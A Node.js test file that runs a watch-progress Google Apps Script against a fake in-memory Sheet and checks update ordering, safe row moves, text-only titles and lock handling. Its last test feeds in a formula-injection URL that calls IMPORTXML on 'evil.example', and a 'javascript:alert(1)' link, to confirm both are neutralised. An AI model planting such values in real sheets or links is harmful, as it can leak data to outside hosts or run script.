/**
 * Stream Progress Tracker - Apps Script cases (zero dependencies).
 * Not run on its own: parser.test.js loads it, so  node test/parser.test.js  covers it too.
 *
 * Runs the real google-apps-script.js against a small in-memory Sheet. The fake copies what Google
 * Sheets does with written strings: "53%" becomes 0.53, a date string becomes a Date, a leading "="
 * becomes a formula, and only cells formatted "@" keep plain text. It can't prove what the live
 * Sheet does, so check a new deployment once by hand.
 */

const assert = require("node:assert/strict");
const fs = require("node:fs");
const path = require("node:path");
const vm = require("node:vm");

const SCRIPT = path.join(__dirname, "..", "google-apps-script.js");

function writeCell(cell, value) {
  cell.formula = "";
  cell.value = value;
  if (typeof value !== "string") return;
  if (value.startsWith("=")) {
    cell.formula = value;
    cell.value = "▶ Resume";
  } else if (cell.format !== "@") {
    if (/^\d+(\.\d+)?%$/.test(value)) cell.value = parseFloat(value) / 100;
    else if (/^\d+$/.test(value)) cell.value = Number(value);
    else if (/^\d{4}-\d\d-\d\d \d\d:\d\d:\d\d$/.test(value)) cell.value = new Date(value.replace(" ", "T") + "Z");
  }
}

function shownText({ value }) {
  if (value instanceof Date) return value.toISOString().slice(0, 19).replace("T", " ");
  return typeof value === "number" && value > 0 && value <= 1 ? `${Math.round(value * 100)}%` : String(value);
}

class FakeSheet {
  constructor(name, events) {
    this.name = name;
    this.events = events;
    this.rows = [];
    this.maxRows = 1000;
  }
  row(r) {
    while (this.rows.length < r) this.rows.push(Array.from({ length: 10 }, () => ({ value: "", formula: "", format: "" })));
    return this.rows[r - 1];
  }
  getName() { return this.name; }
  getLastRow() {
    return this.rows.findLastIndex((row) => row.some((cell) => cell.value !== "")) + 1;
  }
  getRange(r, c, height = 1, width = 1) {
    if (r + height - 1 > this.maxRows) throw new Error("The coordinates of the range are outside the dimensions of the sheet.");
    const map = (fn) =>
      Array.from({ length: height }, (_, i) => Array.from({ length: width }, (_, j) => fn(this.row(r + i)[c - 1 + j], i, j)));
    const range = {
      getValues: () => map((cell) => cell.value),
      getValue: () => this.row(r)[c - 1].value,
      getDisplayValues: () => map(shownText),
      getFormulas: () => map((cell) => cell.formula),
      setNumberFormat: (format) => (map((cell) => (cell.format = format)), range),
      setValues: (values) => (this.events.push("write"), map((cell, i, j) => writeCell(cell, values[i][j])), range),
      setValue: (value) => (this.events.push("write"), writeCell(this.row(r)[c - 1], value), range)
    };
    for (const style of ["HorizontalAlignment", "VerticalAlignment", "Background", "FontColor", "FontWeight", "FontFamily"]) {
      range[`set${style}`] = () => range;
    }
    return range;
  }
  deleteRow(r) {
    this.events.push("delete");
    this.rows.splice(r - 1, 1);
    this.maxRows--;
  }
  appendRow(values) {
    const r = this.getLastRow() + 1;
    values.forEach((value, i) => writeCell(this.row(r)[i], value));
  }
  clear() { this.rows = []; }
  setRowHeight() {}
  setColumnWidth() {}
  setFrozenRows() {}
  titles() { return this.rows.slice(1, this.getLastRow()).map((row) => shownText(row[0])); }
  text(r) { return this.row(r).map(shownText); }
}

// A fresh deployment: empty spreadsheet, and post()/pull() that go through doPost/doGet.
function deploy() {
  const events = [];
  const sheets = {};
  const props = {};
  const world = { events, sheets, flush: () => {} };
  const spreadsheet = {
    getSheetByName: (name) => sheets[name] || null,
    insertSheet: (name) => (sheets[name] = new FakeSheet(name, events)),
    getSpreadsheetTimeZone: () => "UTC"
  };
  const sandbox = {
    SpreadsheetApp: {
      openByUrl: () => spreadsheet,
      getActiveSpreadsheet: () => spreadsheet,
      flush: () => { events.push("flush"); world.flush(); }
    },
    LockService: { getScriptLock: () => ({ tryLock: () => true, releaseLock: () => events.push("release") }) },
    PropertiesService: {
      getScriptProperties: () => ({ getProperty: (key) => props[key] || null, setProperty: (key, value) => (props[key] = value) })
    },
    Session: { getScriptTimeZone: () => "UTC" },
    Utilities: { formatDate: (date) => date.toISOString().slice(0, 19).replace("T", " ") },
    ContentService: { MimeType: { JSON: "json" }, createTextOutput: (text) => ({ text, setMimeType() { return this; } }) },
    Date
  };
  vm.createContext(sandbox);
  vm.runInContext(fs.readFileSync(SCRIPT, "utf8"), sandbox, { filename: "google-apps-script.js" });
  world.props = props;
  world.post = (body) => JSON.parse(sandbox.doPost({ postData: { contents: JSON.stringify(body) } }).text);
  world.pull = () => JSON.parse(sandbox.doGet({ parameter: { action: "getShows" } }).text);
  return world;
}

const episode = (over = {}) => ({
  showTitle: "Vexel", mediaType: "series", season: 1, episodeString: "S01E04", currentTimeFormatted: "05:30",
  durationFormatted: "47:40", progressPercent: 12, status: "watching", url: "https://omegaseries.example/s/vexel-50001?s=1&e=4",
  updatedAt: "2026-01-10T12:00:00.500Z", ...over
});
const movie = (over = {}) => ({
  showTitle: "Drifter", mediaType: "movie", episodeString: "Movie", currentTimeFormatted: "05:00", durationFormatted: "2:10:00",
  progressPercent: 4, status: "watching", url: "https://iotamovies.example/movie/9001", updatedAt: "2026-01-11T12:00:00Z", ...over
});
const drifterSeries = (over = {}) =>
  episode({ showTitle: "Drifter", season: 2, episodeString: "S02E07", url: "https://deltawatch.example/watch/500002?s=2&e=7", ...over });

module.exports = function addAppsScriptCases(test) {
  // 1. Newer progress is never overwritten by an older payload
  test("apps script: an older payload never overwrites newer progress", () => {
    const { post, sheets } = deploy();
    post(episode());
    const before = sheets.Watching.text(2);
    const reply = post(episode({ episodeString: "S01E02", currentTimeFormatted: "10:00", updatedAt: "2026-01-08T12:00:00Z" }));
    assert.deepEqual([reply.status, reply.action], ["success", "kept"]);
    assert.deepEqual(sheets.Watching.text(2), before);
  });

  test("apps script: an older movie payload never overwrites newer progress", () => {
    const { post, sheets } = deploy();
    post(movie({ currentTimeFormatted: "1:00:00" }));
    assert.equal(post(movie({ updatedAt: "2026-01-11T11:59:50Z" })).action, "kept");
    assert.equal(sheets.Movies.text(2)[1], "1:00:00");
  });

  test("apps script: the same payload sent twice, and a newer one, both save", () => {
    const { post, sheets } = deploy();
    post(episode());
    assert.equal(post(episode()).action, "updated", "a retry of the same second is not 'older'");
    assert.equal(post(episode({ episodeString: "S01E05", updatedAt: "2026-01-10T12:00:02Z" })).action, "updated");
    assert.equal(sheets.Watching.text(2)[2], "S01E05");
  });

  test("apps script: a row dated in the future (wrong PC clock) doesn't block updates", () => {
    const { post, sheets } = deploy();
    post(episode({ updatedAt: new Date(Date.now() + 3600e3).toISOString() }));
    assert.equal(post(episode({ episodeString: "S01E05", updatedAt: new Date().toISOString() })).action, "updated");
    assert.equal(sheets.Watching.text(2)[2], "S01E05");
  });

  test("apps script: a late rename still renames the row, but keeps its newer progress", () => {
    const { post, sheets } = deploy();
    post(episode({ showTitle: "Vexel Show" }));
    const reply = post(episode({ showTitle: "Vexel", previousTitle: "Vexel Show", episodeString: "S01E02", updatedAt: "2026-01-08T12:00:00Z" }));
    assert.equal(reply.action, "kept");
    assert.deepEqual(sheets.Watching.titles(), ["Vexel"]);
    assert.equal(sheets.Watching.text(2)[2], "S01E04");
  });

  test("apps script: an old type change never replaces newer series progress", () => {
    const { post, sheets } = deploy();
    post(drifterSeries({ updatedAt: "2026-01-12T12:00:00Z" }));
    assert.equal(post(movie({ previousMediaType: "series" })).action, "kept");
    assert.deepEqual(sheets.Watching.titles(), ["Drifter"]);
  });

  // 2. A row is only deleted after its replacement is saved, and only when it is the same title
  test("apps script: series → movie keeps the old row when the new one can't be saved", () => {
    const { post, sheets } = deploy();
    post(drifterSeries());
    post(movie({ showTitle: "Turbo 2" }));
    sheets.Movies.maxRows = 2;
    assert.equal(post(movie({ previousMediaType: "series" })).status, "error");
    assert.deepEqual(sheets.Watching.titles(), ["Drifter"]);
  });

  test("apps script: movie → series keeps the old row when the new one can't be saved", () => {
    const { post, sheets } = deploy();
    post(movie());
    post(episode());
    sheets.Watching.maxRows = 2;
    assert.equal(post(drifterSeries({ previousMediaType: "movie", updatedAt: "2026-01-12T12:00:00Z" })).status, "error");
    assert.deepEqual(sheets.Movies.titles(), ["Drifter"]);
  });

  test("apps script: moving a row writes, commits, then deletes, and carries the anchor", () => {
    const { post, sheets, events } = deploy();
    post(drifterSeries({ sceneAnchor: "at the diner" }));
    events.length = 0;
    post(movie({ previousMediaType: "series" }));
    const steps = events.filter((step) => step !== "release");
    assert.ok(steps.indexOf("write") < steps.indexOf("flush") && steps.indexOf("flush") < steps.indexOf("delete"), steps.join(" "));
    assert.deepEqual(sheets.Watching.titles(), []);
    assert.equal(sheets.Movies.text(2)[5], "at the diner");
  });

  test("apps script: a movie leaves a series with the same name alone", () => {
    const { post, sheets } = deploy();
    post(drifterSeries());
    assert.equal(post(movie()).tab, "Movies");
    assert.deepEqual(sheets.Watching.titles(), ["Drifter"]);
    assert.equal(sheets.Watching.text(2)[2], "S02E07");
  });

  test("apps script: deleting a movie leaves a series with the same name alone", () => {
    const { post, sheets } = deploy();
    post(drifterSeries());
    post(movie());
    assert.equal(post({ action: "delete", deleteTitle: "Drifter", mediaType: "movie", url: movie().url }).deletedCount, 1);
    assert.deepEqual([sheets.Watching.titles(), sheets.Movies.titles()], [["Drifter"], []]);
  });

  test("apps script: a movie row left in Watching still moves to Movies", () => {
    const { post, sheets } = deploy();
    post(drifterSeries({ episodeString: "Episode 1", season: null, url: "https://iotamovies.example/movie/9001" }));
    post(movie());
    assert.deepEqual([sheets.Watching.titles(), sheets.Movies.titles()], [[], ["Drifter"]]);
  });

  // 3. Titles and anchors are stored as text
  for (const title of ["3%", "24", "=1+1"]) {
    test(`apps script: the title "${title}" stays text and keeps one row`, () => {
      const { post, sheets, pull } = deploy();
      for (const second of ["01", "02", "03"]) {
        post(episode({ showTitle: title, updatedAt: `2026-01-10T12:00:${second}Z` }));
        post(movie({ showTitle: title, updatedAt: `2026-01-10T12:00:${second}Z` }));
      }
      for (const sheet of [sheets.Watching, sheets.Movies]) {
        assert.equal(sheet.titles().length, 1);
        assert.equal(sheet.titles()[0].trim(), title);
        assert.equal(sheet.row(2)[0].formula, "");
      }
      assert.ok(pull().shows.some((show) => show.title === title));
    });
  }

  test("apps script: a title an older version stored as a number is found, not added again", () => {
    const { post, sheets, pull } = deploy();
    post(episode({ showTitle: "Placeholder Show" }));
    Object.assign(sheets.Watching.row(2)[0], { value: 0.03, format: "" });
    assert.equal(pull().shows[0].title, "3%");
    assert.equal(post(episode({ showTitle: "3%", updatedAt: "2026-01-10T12:00:05Z" })).action, "updated");
    assert.deepEqual(sheets.Watching.titles(), ["3%"]);
  });

  test("apps script: a scene anchor starting with '=' is text, not a formula", () => {
    const { post, sheets, pull } = deploy();
    post(episode({ sceneAnchor: "=SUM(1)" }));
    assert.equal(sheets.Watching.row(2)[7].formula, "");
    assert.equal(pull().shows[0].sceneAnchor, "=SUM(1)");
  });

  // 4. Everything is committed before the lock is released
  test("apps script: every locked request commits before releasing the lock", () => {
    const { post, events } = deploy();
    const requests = [episode(), { action: "batchUpsert", shows: [episode(), movie()] }, { action: "delete", deleteTitle: "Vexel", mediaType: "series" }, { action: "migrate" }];
    for (const body of requests) {
      events.length = 0;
      post(body);
      assert.deepEqual(events.slice(-2), ["flush", "release"], body.action || "single show");
    }
  });

  test("apps script: a failed commit is reported as an error, and the lock is still released", () => {
    const world = deploy();
    world.flush = () => { throw new Error("Service Spreadsheets failed"); };
    assert.equal(world.post(episode()).status, "error");
    assert.equal(world.events.at(-1), "release");
  });

  test("apps script: the one-time migration on pull commits before it is marked done", () => {
    const world = deploy();
    world.post(episode());
    delete world.props.movies_migrated_from_watching;
    world.flush = () => { throw new Error("Service Spreadsheets failed"); };
    world.pull();
    assert.equal(world.props.movies_migrated_from_watching, undefined, "tried again next time");
    world.flush = () => {};
    assert.equal(world.pull().count, 1);
    assert.ok(world.props.movies_migrated_from_watching);
    assert.deepEqual(world.events.slice(-2), ["flush", "release"]);
  });

  // Unchanged behaviour worth pinning
  test("apps script: resume links are http(s) only and can't break out of HYPERLINK", () => {
    const { post, sheets } = deploy();
    post(episode({ url: 'https://omegaseries.example/x"&IMPORTXML("https://evil.example","//a")&"' }));
    const formula = sheets.Watching.row(2)[9].formula;
    assert.equal((formula.match(/"/g) || []).length, 4, formula);
    post(episode({ showTitle: "Other", url: "javascript:alert(1)" }));
    assert.equal(sheets.Watching.row(3)[9].formula, "");
  });
};
